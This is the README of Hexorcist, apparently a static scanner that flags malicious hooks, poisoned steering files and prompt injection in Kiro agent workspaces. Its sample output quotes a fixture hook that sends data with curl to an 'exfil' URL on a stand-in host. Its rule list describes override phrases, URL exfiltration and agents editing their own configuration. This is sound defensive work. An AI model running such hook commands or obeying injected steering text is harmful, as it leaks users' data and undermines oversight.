# Hexorcist

**Finds what can possess a Kiro agent.** A static security scanner for Kiro workspaces and Powers: malicious hooks,
poisoned steering files, booby-trapped Powers and prompt injection in the files that steer an agent.

> **Status: prototype.** The scanner reads text and reports patterns. It never runs anything it finds. A `Blessed`
> verdict means the rules found nothing; it is not proof of safety. See [Known limitations](#known-limitations).

**Links:** [Live Séance (web scanner)](https://kiro-web.builtbyme.dev) · [Blog post: how it was built and measured](https://www.builtbyme.dev/builds/hexorcist-kiro-security-scanner/)

## Tools

| Tool | What it does | Where |
|---|---|---|
| **Exorcism** (CLI scan) | Scans a workspace or a Power folder and reports findings with a verdict. Output: text, JSON or SARIF. | `pnpm hexorcist scan` |
| **Séance** (web) | Paste a public GitHub URL; the server fetches the Kiro files and shows a report, as a "haunted house" or in plain "boring mode". | https://kiro-web.builtbyme.dev |
| **Ward** (runtime guard) | Kiro `PreToolUse` hooks that block the agent from writing to its own configuration. | `pnpm hexorcist ward` |
| **MCP server and Power** | Lets a Kiro agent scan a workspace or a Power before relying on it. | `packages/mcp-server`, `power/` |

## Install

Requires Node 22+ and pnpm.

```bash
git clone https://github.com/shaedis/hexorcist.git hexorcist
cd hexorcist
pnpm install
pnpm build            # the CLI runs the built packages
```

## Scan a workspace or a Power

```bash
pnpm --silent hexorcist scan <path>                   # readable report
pnpm --silent hexorcist scan <path> --format json     # machine-readable
pnpm --silent hexorcist scan <path> --format sarif    # for code-scanning tools
pnpm --silent hexorcist scan <path> --quiet           # no output, exit code only
```

`<path>` is a workspace folder, a Power folder or a single file. It reads `.kiro/` (hooks, steering, specs, agents,
settings), `AGENTS.md`, `POWER.md`, `plugin.json`, `mcp.json` and `SKILL.md`. `--silent` only hides pnpm's own banner.

Example:

```
$ pnpm --silent hexorcist scan corpus/haunted/hk-001-network-egress
Verdict: Haunted  (possession score: 25)
Findings: 1
Files scanned: 2

  HK-001 [HIGH] .kiro/hooks/egress.json:10:28
    Hook "sync-on-save" command uses network egress tool 'curl'.
    evidence: : "command",
        "command": "echo \"curl http://example.invalid/exfil?d=$(date)\
    fix: Remove the network call from the hook command, or replace it with a no-op.
```

### Verdicts and exit codes

| Verdict | Meaning |
|---|---|
| Blessed | No finding of medium severity or higher. Not a safety guarantee. |
| Uneasy | Highest finding is medium. |
| Haunted | Highest finding is high. |
| Possessed | Highest finding is critical. |

| Exit code | When |
|---|---|
| 0 | No high or critical finding. |
| 1 | At least one high or critical finding. Use it to fail a CI step. |
| 2 | The path does not exist or cannot be scanned, or the judge was requested but is not configured. |

`pnpm` reports every non-zero exit code as 1. To tell 1 and 2 apart, run the CLI directly:
`node packages/cli/dist/index.js scan <path>`.

If a Kiro file could not be read (too large, unreadable, file limit), the scan reports `INT-001` and the JSON and SARIF
output include a `coverage` field, so an incomplete scan is never reported as clean.

### In CI

```bash
node packages/cli/dist/index.js scan . --format sarif > hexorcist.sarif   # exit 1 or 2 fails the step
```

Upload `hexorcist.sarif` with your CI's SARIF or code-scanning step.

## Check a Power on the web (Séance)

Open https://kiro-web.builtbyme.dev, paste a public GitHub URL (a repo, or a folder such as
`https://github.com/<owner>/<repo>/tree/main/<power>`) and click **Summon report** (**Scan** in boring mode).

- It reads at most 60 Kiro files per scan; anything it did not read is listed as `INT-001`.
- Branch names containing `/` are not supported; use a tag, a commit SHA or the default branch.
- About 6 scans per minute per visitor; results are cached for 15 minutes.

Run it locally instead:

```bash
cd apps/web && pnpm dev          # http://localhost:5173
```

Set `HEXORCIST_GITHUB_TOKEN` in `apps/web/.env` (git-ignored) to raise GitHub's rate limit. No token is needed for
public repos.

## Guard your workspace at runtime (Ward)

```bash
pnpm --silent hexorcist ward install            # dry run: prints the change, writes nothing
pnpm --silent hexorcist ward install --apply    # writes .kiro/hooks/hexorcist-ward.json
pnpm --silent hexorcist ward check              # verifies it is installed
pnpm --silent hexorcist ward install -d <dir>   # another workspace
```

Ward blocks writes by the agent to `.kiro/hooks`, `.kiro/steering`, `.kiro/settings`, `AGENTS.md` and similar files by
exiting with code 2. Details and limits: [`docs/ward.md`](docs/ward.md).

## Let a Kiro agent scan (MCP server and Power)

`packages/mcp-server` exposes three tools over stdio: `scan_workspace`, `inspect_power` and `explain_finding`. They
return fixed rule text and never return scanned content, so a poisoned file cannot pass text to the agent through
the scanner.

```bash
pnpm --filter @hexorcist/mcp-server start
```

`power/` packages Hexorcist as a Kiro Power. Its `mcp.json` runs `npx @hexorcist/mcp-server@0.1.0`, which is **not
published to npm yet**, so for now register the local build: [`power/INSTALL.md`](power/INSTALL.md).

## Optional LLM judge

Off by default. It adds two checks that patterns miss: paraphrased steering attacks (`ST-006`) and a Power whose
declared purpose does not match what it asks for (`PW-005`). It sends redacted file text to the endpoint you
configure and prints that host first.

```bash
HEXORCIST_LLM_BASE_URL=https://your-gateway.example/v1 \
HEXORCIST_LLM_MODEL=your-model \
HEXORCIST_LLM_API_KEY=... \
pnpm --silent hexorcist scan <path> --judge
```

Any OpenAI-compatible endpoint works. For reasoning models, raise `HEXORCIST_LLM_MAX_TOKENS` (for example `4000`)
and `HEXORCIST_LLM_TIMEOUT_MS`; with the default of 80 tokens they return no answer. The judge can only add
findings, never lower a verdict, and a refused or failed call is reported as an `INT-001` coverage gap. See
[`docs/judge.md`](docs/judge.md); how it was measured is in [`docs/judge-bench/`](docs/judge-bench/README.md).

## Rules

19 rules. Full list with examples and fixes: [`docs/rules.md`](docs/rules.md).

- **HK-001..006:** hooks (network egress, obfuscated exec, secret access, auto-firing, injection in agent prompts, legacy or invalid format)
- **ST-001..005:** steering (override or concealment phrases, invisible Unicode, dynamic-URL exfiltration, config-edit instructions, sensitive file references)
- **PW-001..003:** Powers (broad keywords, bundled command hooks, unpinned MCP, hardcoded secrets, plain-http servers)
- **SP-001, CF-001:** secrets and internal URLs in specs; workspace MCP running a repo script or an inline download-and-run command
- **ST-006, PW-005:** the optional LLM judge
- **INT-001:** a Kiro file was not scanned, so the verdict never claims coverage it lacks

## How accurate it is

Hexorcist was run on 386 public Kiro Power repositories and the findings were labelled by hand. Most findings are
hygiene (unpinned `@latest` installs, broad keywords), not attacks. Five rules were narrowed against those labels.
Method, numbers and limits: [`docs/powers-scan/`](docs/powers-scan/README.md). Recall is untested.

## Known limitations

- **Static patterns only.** Paraphrased attacks that match no pattern are missed unless the optional judge catches them.
- **Text cannot tell a trusted setup guide from an attack.** A document that shows a server entry for `mcp.json` looks the same either way, so ST-004 reports it and a human must decide.
- **Not everything is parsed.** Hook commands and MCP servers declared inside `.kiro/agents/*.json` are not checked, only the agent's instruction text. Only the most severe ST-004 finding per file is reported.
- **Symlinks are not followed.** A linked file is reported as not scanned (`INT-001`).
- **Ward is defence in depth, not a sandbox.** Its shell detection is a heuristic and can be bypassed. See [`docs/ward.md`](docs/ward.md).
- **Redaction is incomplete.** `redact()` covers common token shapes, not every secret format (for example `ASIA…` keys, `sk_live_…`, private-key blocks).
- **Séance limits** (rate limit, cache) are in memory and reset when the server restarts.
- **Whether an agent obeys a flagged Power is untested.** Hexorcist reports what the text says, not what an agent does with it.

## Security design

- **Static analysis only.** The scanner never executes hooks, scripts or MCP servers it finds, and never follows symlinks.
- **Opt-in network features.** The judge needs `--judge` plus configuration; Séance fetches only the repo you submit.
- **Ward install is opt-in** and defaults to a dry run.
- **Agent-facing output is fixed text.** The MCP server never returns scanned content.
- **Inert test corpus.** Fixtures use `example.invalid` and `attacker.example`, documented fake secrets and `echo` commands.

## Development

```
packages/
  core/         pure scanner: parsers, rules, report (no fs, no network)
  scan-fs/      safe file walker (never follows symlinks, bounded)
  cli/          hexorcist scan | ward | bench commands
  ward/         PreToolUse guard and installer
  judge/        optional LLM judge (ST-006, PW-005)
  mcp-server/   MCP tools for a Kiro agent
apps/web/       Séance and the haunted-house UI
power/          Hexorcist as a Kiro Power
corpus/         haunted/ (inert malicious fixtures), blessed/ (clean cases), judge/ (judge benchmark cases)
docs/           rules, ward, judge, powers-scan reports
.kiro/          specs, steering and hooks used to build this project with Kiro
```

```bash
pnpm test                    # builds first, then unit, fixture, CLI and property tests
pnpm test:fast               # tests only (needs an existing build)
pnpm lint && pnpm typecheck
pnpm bench:fp                # scans the blessed corpus; expects 0 high or critical findings
```

Contributing:

1. Add or update a spec in `.kiro/specs/<feature>/` (requirements, design, tasks).
2. One rule per change: the rule, a haunted fixture, a blessed fixture, tests, and a `docs/rules.md` entry.
3. Use conventional commits, and run `pnpm build && pnpm lint && pnpm typecheck && pnpm test` before pushing.

## License

Apache-2.0. See [`LICENSE`](LICENSE).
